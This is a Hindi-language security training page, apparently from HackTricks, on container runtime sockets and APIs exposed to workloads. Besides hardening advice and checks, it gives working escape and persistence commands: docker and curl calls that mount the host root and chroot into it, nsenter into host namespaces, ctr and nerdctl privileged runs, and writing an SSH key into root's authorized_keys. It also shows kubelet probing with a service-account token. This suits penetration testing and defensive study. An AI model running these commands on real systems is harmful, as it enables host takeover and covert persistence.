# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>रनटाइम API और डेमन का एक्सपोज़र

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>अवलोकन

कंटेनर में सेंधमारी के कई वास्तविक मामले किसी नेमस्पेस से बाहर निकलने से शुरू ही नहीं होते। वे रनटाइम कंट्रोल प्लेन तक पहुँच से शुरू होते हैं। अगर कोई वर्कलोड माउंट किए गए Unix सॉकेट या एक्सपोज़्ड TCP लिसनर के ज़रिए `dockerd`, `containerd`, CRI-O, Podman या kubelet से बात कर सकता है, तो हमलावर बेहतर विशेषाधिकारों वाला नया कंटेनर बनाने का अनुरोध कर सकता है, होस्ट फ़ाइल सिस्टम माउंट कर सकता है, होस्ट नेमस्पेस में शामिल हो सकता है या नोड की संवेदनशील जानकारी हासिल कर सकता है। ऐसे मामलों में, रनटाइम API ही असली सुरक्षा सीमा है, और इससे समझौता करना व्यवहारतः होस्ट से समझौता करने के करीब है।

इसीलिए रनटाइम सॉकेट के एक्सपोज़र को कर्नेल सुरक्षा उपायों से अलग दर्ज किया जाना चाहिए। सामान्य seccomp, क्षमताओं और MAC प्रतिबंधों वाला कंटेनर भी होस्ट से समझौते से बस एक API कॉल दूर हो सकता है, अगर उसके भीतर `/var/run/docker.sock` या `/run/containerd/containerd.sock` माउंट किया गया हो। मौजूदा कंटेनर का कर्नेल आइसोलेशन ठीक वैसे काम कर रहा हो सकता है जैसा उसे करना चाहिए, जबकि रनटाइम प्रबंधन प्लेन पूरी तरह एक्सपोज़्ड हो।

## <span class="translation-source-anchor" id="daemon-access-models"></span>डेमन तक पहुँच के मॉडल

Docker Engine पारंपरिक रूप से अपना विशेषाधिकार-प्राप्त API स्थानीय Unix सॉकेट `unix:///var/run/docker.sock` के ज़रिए एक्सपोज़ करता है। पहले यह अक्सर TCP लिसनर, जैसे `tcp://0.0.0.0:2375`, या `2376` पर TLS-सुरक्षित लिसनर के ज़रिए दूरस्थ रूप से भी एक्सपोज़ किया जाता था। मज़बूत TLS और क्लाइंट प्रमाणीकरण के बिना डेमन को दूरस्थ रूप से एक्सपोज़ करने से Docker API प्रभावी रूप से दूरस्थ रूट इंटरफ़ेस बन जाता है।

containerd, CRI-O, Podman और kubelet भी इसी तरह के उच्च-प्रभाव वाले अटैक सरफ़ेस एक्सपोज़ करते हैं। नाम और कार्यप्रवाह अलग हैं, लेकिन तर्क वही है। अगर इंटरफ़ेस कॉल करने वाले को वर्कलोड बनाने, होस्ट पथ माउंट करने, क्रेडेंशियल हासिल करने या चल रहे कंटेनरों में बदलाव करने देता है, तो वह इंटरफ़ेस विशेषाधिकार-प्राप्त प्रबंधन चैनल है और उसके साथ उसी के अनुरूप व्यवहार किया जाना चाहिए।

कंटेनर-प्रबंधन वेब UI स्थानीय खाते को सीधे सॉकेट तक पहुँच दिए बिना भी यही सुरक्षा सीमा एक्सपोज़ कर सकता है। उदाहरण के लिए, [Portainer issue #493](https://github.com/portainer/portainer/issues/493) में पुराने 1.11.1 बिल्ड में बिना प्रमाणीकरण के एडमिनिस्ट्रेटर पासवर्ड रीसेट करने की समस्या दर्ज की गई थी। स्थानीय रूप से पहुँच योग्य UI को केवल जाँच के लिए एक सुराग मानें: इंस्टॉल किए गए बिल्ड और प्रमाणीकरण व्यवहार, वास्तविक एडमिनिस्ट्रेटर नियंत्रण, और यह पुष्टि करें कि क्या उसका प्रबंधित एंडपॉइंट लिखने योग्य होस्ट बाइंड माउंट के साथ कंटेनर बना सकता है। [Portainer के दस्तावेज़ बताते हैं](https://docs.portainer.io/admin/environments/add/docker/socket) कि सॉकेट-आधारित प्रबंधन के लिए Docker सॉकेट तक पहुँच आवश्यक है; रूटलेस या प्रतिबंधित एंडपॉइंट से होस्ट पर पड़ने वाला प्रभाव बदल जाता है। केवल किसी प्रोसेस के नाम, पोर्ट या वर्ज़न स्ट्रिंग से प्रमाणीकरण की खामी या होस्ट-रूट तक पहुँच का अनुमान न लगाएँ।

जाँचने योग्य आम स्थानीय पथ:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

पुराने या अधिक विशिष्ट स्टैक `dockershim.sock`, `frakti.sock` या `rktlet.sock` जैसे एंडपॉइंट भी एक्सपोज़ कर सकते हैं। आधुनिक परिवेशों में ये कम आम हैं, लेकिन मिलने पर इनके साथ भी उतनी ही सावधानी बरतनी चाहिए, क्योंकि ये सामान्य एप्लिकेशन सॉकेट नहीं, बल्कि रनटाइम-कंट्रोल सरफ़ेस हैं।

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>प्रबंधन प्रॉक्सी पर Docker API के समकक्ष माउंट रूपों की पुष्टि करें

एक प्रबंधन UI कंटेनर बनाने की अनुमति दे सकता है, जबकि होस्ट बाइंड माउंट पर रोक लगा सकता है। `HostConfig.Binds` स्ट्रिंग और `HostConfig.Mounts` ऑब्जेक्ट—दोनों Docker API के ज़रिए बाइंड माउंट का अनुरोध कर सकते हैं। Portainer के कंटेनर-निर्माण प्रॉक्सी ने `Binds` की जाँच की, लेकिन `Type: "bind"` वाली `Mounts` प्रविष्टियों को नज़रअंदाज़ कर दिया। कंटेनर बनाने का अधिकार रखने वाला प्रमाणित गैर-प्रशासक, बाइंड-माउंट प्रतिबंध के बावजूद वैकल्पिक फ़ील्ड का उपयोग कर सकता था।<sup>[[3]](#references)[[4]](#references)</sup> अनुरोध के मुख्य भाग का प्रासंगिक अंश यह है:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

यदि प्रभावित प्रॉक्सी अनुरोध स्वीकार कर लेती है, तो डेमन अपने विशेषाधिकारों से स्रोत को माउंट करता है; रीड-राइट माउंट कंटेनर को होस्ट की फ़ाइलों तक पहुँच दे सकता है। यह प्रॉक्सी के प्राधिकरण में कमी है, Docker डेमन तक अनधिकृत पहुँच नहीं। प्रॉक्सी के बाइंड-माउंट प्रतिबंध का आकलन करते समय API के दोनों रूपों की जाँच करें।<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>सुरक्षित रिमोट पहुँच

यदि डेमन को लोकल सॉकेट के बाहर उपलब्ध कराना आवश्यक हो, तो कनेक्शन को TLS से सुरक्षित रखना चाहिए; और बेहतर होगा कि पारस्परिक प्रमाणीकरण भी हो, ताकि डेमन क्लाइंट की और क्लाइंट डेमन की पुष्टि कर सके। सुविधा के लिए Docker डेमन को सादे HTTP पर खोलने की पुरानी आदत, कंटेनर प्रशासन की सबसे ख़तरनाक गलतियों में से एक है, क्योंकि इसका API इतना शक्तिशाली है कि सीधे विशेषाधिकार-युक्त कंटेनर बनाए जा सकते हैं।

Docker कॉन्फ़िगरेशन का पुराना पैटर्न कुछ ऐसा दिखता था:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

systemd-आधारित होस्ट पर, डेमन संचार `fd://` के रूप में भी दिख सकता है। इसका अर्थ है कि प्रक्रिया सीधे सॉकेट से बाइंड करने के बजाय systemd से पहले से खुला हुआ सॉकेट प्राप्त करती है। मुख्य सीख सटीक सिंटैक्स नहीं, बल्कि उसका सुरक्षा-संबंधी परिणाम है। जैसे ही डेमन कड़े अनुमति-नियंत्रण वाले लोकल सॉकेट से बाहर सुनने लगता है, ट्रांसपोर्ट सुरक्षा और क्लाइंट प्रमाणीकरण वैकल्पिक मज़बूतीकरण नहीं, बल्कि अनिवार्य हो जाते हैं।

## <span class="translation-source-anchor" id="abuse"></span>दुरुपयोग

यदि रनटाइम सॉकेट मौजूद है, तो पुष्टि करें कि वह कौन-सा है, क्या कोई संगत क्लाइंट उपलब्ध है, और क्या रॉ HTTP या gRPC के ज़रिए पहुँच संभव है:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

ये कमांड इसलिए उपयोगी हैं क्योंकि इनसे मृत पाथ, माउंट किया गया लेकिन पहुँच से बाहर सॉकेट, और सक्रिय विशेषाधिकार-युक्त API—इनके बीच अंतर पता चलता है। यदि क्लाइंट सफल होता है, तो अगला सवाल यह है कि क्या API होस्ट बाइंड माउंट या होस्ट नेमस्पेस साझा करने वाला नया कंटेनर शुरू कर सकती है।

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>कोई क्लाइंट इंस्टॉल न हो तो

`docker`, `podman` या किसी अन्य उपयोगकर्ता-अनुकूल CLI का न होना यह नहीं दर्शाता कि सॉकेट सुरक्षित है। Docker Engine अपने Unix सॉकेट पर HTTP बोलता है, और Podman `podman system service` के ज़रिए Docker-संगत API और Libpod-नेटिव API—दोनों उपलब्ध कराता है। इसका मतलब है कि केवल `curl` वाला न्यूनतम परिवेश भी डेमन को चलाने के लिए पर्याप्त हो सकता है:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

`open_basedir` से सीमित PHP कोड निष्पादन में, [Unix सॉकेट कनेक्शन एक अलग रास्ता बने रहते हैं](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir), बशर्ते PHP प्रक्रिया के पास कनेक्ट करने की OS अनुमति हो।

पोस्ट-एक्सप्लॉइटेशन के दौरान यह बात मायने रखती है, क्योंकि रक्षक कभी-कभी सामान्य क्लाइंट बाइनरी हटा देते हैं, लेकिन प्रबंधन सॉकेट को माउंट रहने देते हैं। Podman होस्ट पर याद रखें कि rootful और rootless डिप्लॉयमेंट में अहम पाथ अलग-अलग होते हैं: rootful सेवा इंस्टेंस के लिए `unix:///run/podman/podman.sock` और rootless इंस्टेंस के लिए `unix://$XDG_RUNTIME_DIR/podman/podman.sock`।

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>पूरा उदाहरण: Docker सॉकेट से होस्ट रूट तक

अगर `docker.sock` तक पहुँचा जा सकता है, तो पारंपरिक तरीका एक नया कंटेनर शुरू करना है, जो होस्ट के रूट फ़ाइल सिस्टम को माउंट करे, और फिर उसमें `chroot` करे:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

इससे Docker डेमन के ज़रिए सीधे होस्ट-रूट पर कमांड चलाने की सुविधा मिलती है। इसका असर केवल फ़ाइलें पढ़ने तक सीमित नहीं है। नए कंटेनर के भीतर पहुँचने के बाद, हमलावर होस्ट की फ़ाइलों में बदलाव कर सकता है, क्रेडेंशियल हासिल कर सकता है, स्थायी पहुँच के साधन स्थापित कर सकता है या अतिरिक्त विशेषाधिकार-प्राप्त वर्कलोड शुरू कर सकता है।

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>पूरा उदाहरण: Docker सॉकेट से होस्ट नेमस्पेस तक

अगर हमलावर केवल फ़ाइल सिस्टम तक पहुँचने के बजाय नेमस्पेस में प्रवेश करना चाहता है:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

इस तरीके में मौजूदा कंटेनर का शोषण करने के बजाय, रनटाइम से स्पष्ट रूप से होस्ट नेमस्पेस उजागर करने वाला नया कंटेनर बनवाकर होस्ट तक पहुँचा जाता है।

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Docker सॉकेट के ज़रिए स्थायी पहुँच का तरीका

रनटाइम नियंत्रण का इस्तेमाल एक बार चलने वाले शेल के बजाय स्थायी पहुँच के लिए भी किया जा सकता है। सामान्य तरीका यह है कि होस्ट माउंट वाला एक सहायक कंटेनर बनाया जाए, माउंट किए गए होस्ट फ़ाइल सिस्टम में अधिकृत पहुँच-सामग्री या स्टार्टअप हुक लिखा जाए, और फिर पुष्टि की जाए कि होस्ट उसे उपयोग करता है।

उदाहरण का स्वरूप:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

इसी तरीके से ऑपरेटर के उद्देश्य के अनुसार systemd यूनिट, cron फ़्रैगमेंट, ऐप्लिकेशन स्टार्टअप फ़ाइलों या SSH कुंजियों को भी निशाना बनाया जा सकता है। अहम बात यह है कि स्थायी बदलाव रनटाइम डेमन के होस्ट-स्तरीय फ़ाइल सिस्टम अधिकार के ज़रिए किया जाता है, न कि मूल कंटेनर में अतिरिक्त विशेषाधिकारों के ज़रिए।

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Raw Docker API के ज़रिए सहायक कंटेनर तक पहुँचना

जब Docker CLI मौजूद न हो, तो Unix सॉकेट पर HTTP के ज़रिए उसी होस्ट-माउंट सहायक कंटेनर वाले तरीके को चलाया जा सकता है। सामान्य क्रम है: API की पुष्टि करना, होस्ट बाइंड माउंट वाला सहायक कंटेनर बनाना, उसे शुरू करना, एक exec इंस्टेंस बनाना और उस exec को शुरू करना।

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

अंतिम `/exec/<id>/start` अनुरोध, लौटाए गए exec ID पर निर्भर करता है; लेकिन सुरक्षा का मुद्दा JSON के सटीक विवरण से स्वतंत्र है: रूटफुल Docker डेमन तक कच्ची API पहुँच से अधिक शक्तिशाली सहायक वर्कलोड का अनुरोध किया जा सकता है।

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>पूरा उदाहरण: containerd सॉकेट

माउंट किया हुआ `containerd` सॉकेट आम तौर पर उतना ही ख़तरनाक होता है:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

अगर Docker जैसा कोई क्लाइंट मौजूद हो, तो `nerdctl` अक्सर `ctr` से ज़्यादा सुविधाजनक होता है, क्योंकि इसमें `--privileged`, `--pid=host` और `-v` जैसे परिचित फ़्लैग उपलब्ध होते हैं:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

इसका असर फिर से होस्ट पर नियंत्रण हासिल करना है। Docker-विशिष्ट टूलिंग मौजूद न होने पर भी, कोई अन्य रनटाइम API वही प्रशासनिक शक्ति दे सकता है। Kubernetes नोड पर, `crictl` भी जानकारी जुटाने और कंटेनर से इंटरैक्ट करने के लिए पर्याप्त हो सकता है, क्योंकि यह सीधे CRI एंडपॉइंट से संवाद करता है।

### <span class="translation-source-anchor" id="buildkit-socket"></span>BuildKit सॉकेट

`buildkitd` को आसानी से नज़रअंदाज़ किया जा सकता है, क्योंकि लोग अक्सर इसे "सिर्फ़ बिल्ड बैकएंड" मानते हैं, लेकिन यह डेमन अब भी एक विशेषाधिकार-प्राप्त नियंत्रण-पटल है। पहुँच योग्य `buildkitd.sock` हमलावर को मनमाने बिल्ड चरण चलाने, वर्कर की क्षमताएँ जाँचने और समझौता किए गए परिवेश से स्थानीय कॉन्टेक्स्ट इस्तेमाल करने की सुविधा दे सकता है, और अगर डेमन को इसकी अनुमति देने के लिए कॉन्फ़िगर किया गया हो, तो `network.host` या `security.insecure` जैसे ख़तरनाक एंटाइटलमेंट का अनुरोध करने की भी।

शुरुआती तौर पर ये उपयोगी कार्रवाइयाँ हैं:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

अगर डेमन बिल्ड अनुरोध स्वीकार करता है, तो जाँचें कि क्या असुरक्षित एंटाइटलमेंट उपलब्ध हैं:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

सटीक असर डेमन के कॉन्फ़िगरेशन पर निर्भर करता है, लेकिन उदार एंटाइटलमेंट वाली रूटफुल BuildKit सेवा डेवलपरों की कोई हानिरहित सुविधा नहीं है। इसे एक और महत्वपूर्ण प्रशासनिक आक्रमण-सतह मानें, विशेषकर CI रनर और साझा बिल्ड नोड पर।

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>TCP पर Kubelet API

kubelet कंटेनर रनटाइम नहीं है, लेकिन यह फिर भी नोड प्रबंधन प्लेन का हिस्सा है और अक्सर उसी ट्रस्ट बाउंड्री चर्चा में आता है। यदि kubelet का सुरक्षित पोर्ट `10250` वर्कलोड से पहुँच योग्य है, या नोड क्रेडेंशियल, kubeconfig या प्रॉक्सी अधिकार उजागर हैं, तो हमलावर Pods की सूची बना सकता है, लॉग प्राप्त कर सकता है, या Kubernetes API सर्वर के admission path को छुए बिना नोड के स्थानीय कंटेनरों में कमांड चला सकता है।

सस्ती खोज से शुरुआत करें:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

यदि kubelet या API-सर्वर प्रॉक्सी पथ `exec` को अधिकृत करता है, तो WebSocket-सक्षम क्लाइंट इसका उपयोग नोड के अन्य कंटेनरों में कोड चलाने के लिए कर सकता है। इसीलिए केवल `nodes/proxy` पर `get` अनुमति होना भी सुनने में जितना लगता है, उससे अधिक ख़तरनाक है: अनुरोध फिर भी ऐसे kubelet एंडपॉइंट तक पहुँच सकता है जो कमांड चलाते हैं, और kubelet के साथ ये सीधे संवाद सामान्य Kubernetes ऑडिट लॉग में दिखाई नहीं देते।<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>जाँच

इन जाँचों का उद्देश्य यह पता लगाना है कि क्या कंटेनर किसी ऐसे प्रबंधन प्लेन तक पहुँच सकता है जिसे ट्रस्ट बाउंड्री के बाहर रहना चाहिए था।

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

यहाँ दिलचस्प बात:

- माउंट किया हुआ रनटाइम सॉकेट आम तौर पर केवल जानकारी उजागर करने के बजाय सीधे प्रशासनिक नियंत्रण का साधन होता है।
- TLS के बिना `2375` पर TCP लिसनर को रिमोट-कम्प्रोमाइज़ की स्थिति मानना चाहिए।
- `DOCKER_HOST` जैसे एनवायरनमेंट वेरिएबल अक्सर बताते हैं कि वर्कलोड को होस्ट रनटाइम से बात करने के लिए जानबूझकर बनाया गया था।

## <span class="translation-source-anchor" id="runtime-defaults"></span>रनटाइम के डिफ़ॉल्ट

| रनटाइम / प्लेटफ़ॉर्म | डिफ़ॉल्ट स्थिति | डिफ़ॉल्ट व्यवहार | कमज़ोर करने के आम मैन्युअल तरीके |
| --- | --- | --- | --- |
| Docker Engine | डिफ़ॉल्ट रूप से स्थानीय Unix सॉकेट | `dockerd` स्थानीय सॉकेट पर सुनता है और डेमन आम तौर पर rootful होता है | `/var/run/docker.sock` को माउंट करना, `tcp://...:2375` को उजागर करना, `2376` पर कमजोर या अनुपस्थित TLS |
| Podman | डिफ़ॉल्ट रूप से डेमन-रहित CLI | सामान्य स्थानीय उपयोग के लिए लंबे समय तक चलने वाले विशेषाधिकार-प्राप्त डेमन की आवश्यकता नहीं होती; `podman system service` सक्षम होने पर API सॉकेट फिर भी उपलब्ध कराए जा सकते हैं | `podman.sock` को उपलब्ध कराना, सेवा को व्यापक रूप से चलाना, रूट-आधारित API का उपयोग |
| containerd | स्थानीय विशेषाधिकार-प्राप्त सॉकेट | स्थानीय सॉकेट के माध्यम से उपलब्ध कराया गया प्रशासनिक API, जिसका उपयोग आम तौर पर उच्च-स्तरीय टूल करते हैं | `containerd.sock` को माउंट करना, `ctr` या `nerdctl` को व्यापक पहुँच देना, विशेषाधिकार-प्राप्त नेमस्पेस उपलब्ध कराना |
| CRI-O | स्थानीय विशेषाधिकार-प्राप्त सॉकेट | CRI एंडपॉइंट नोड पर स्थानीय विश्वसनीय घटकों के लिए बनाया गया है | `crio.sock` को माउंट करना, CRI एंडपॉइंट को अविश्वसनीय वर्कलोड के लिए उपलब्ध कराना |
| Kubernetes kubelet | नोड पर स्थानीय प्रबंधन API | Kubelet को Pods से व्यापक रूप से पहुँच योग्य नहीं होना चाहिए; प्रमाणीकरण और प्राधिकरण के आधार पर इसकी पहुँच से Pod की स्थिति, क्रेडेंशियल और निष्पादन सुविधाएँ उजागर हो सकती हैं | kubelet सॉकेट या प्रमाणपत्र माउंट करना, kubelet का कमज़ोर प्रमाणीकरण, होस्ट नेटवर्किंग के साथ kubelet एंडपॉइंट तक पहुँच |



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [containerd सॉकेट का दुरुपयोग भाग 1](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Kubernetes API Server को बायपास करने के जोखिम](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Portainer सुरक्षा सलाह — HostConfig.Mounts के ज़रिए बाइंड-माउंट प्रतिबंध को बायपास करना](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist — वर्चुअलाइज़ेशन सुरक्षा: ESXi और Proxmox रैनसमवेयर के मामले](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
